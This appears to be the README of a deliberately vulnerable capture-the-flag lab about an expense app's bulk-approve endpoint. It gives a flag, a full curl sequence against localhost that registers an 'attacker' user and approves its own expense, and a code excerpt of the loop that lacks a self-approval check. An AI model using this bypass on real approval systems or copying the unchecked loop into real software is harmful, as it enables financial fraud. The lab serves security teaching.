# Self-Approval Flaw — Hard

**Category:** 08-business-logic
**Flag:** `FLAG{self_approval_hard_ok}`

## Objective

The single-expense approve endpoint is genuinely fixed now. There's
also a bulk-approve feature for clearing a backlog.

## Run

```bash
./run.sh   # port 16403
```

## Curl

```bash
curl -s -X POST http://localhost:16403/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:16403/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
EID=$(curl -s -X POST http://localhost:16403/api/expenses -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' -d '{"amount":5000}' | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")

curl -s -X POST http://localhost:16403/api/expenses/bulk-approve \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d "{\"ids\":[$EID]}"
```

## The Bug

```js
for (const id of ids) {
  expense.approved = true;         // 🚨 no self-check anywhere in this loop
  expense.approvedBy = req.userId;
}
```

The single-item endpoint learned not to let you approve your own
expense. The bulk endpoint, built separately for a different workflow,
never learned the same lesson — loop through your own expense's id
alongside any others and it goes through exactly the same as everyone
else's.
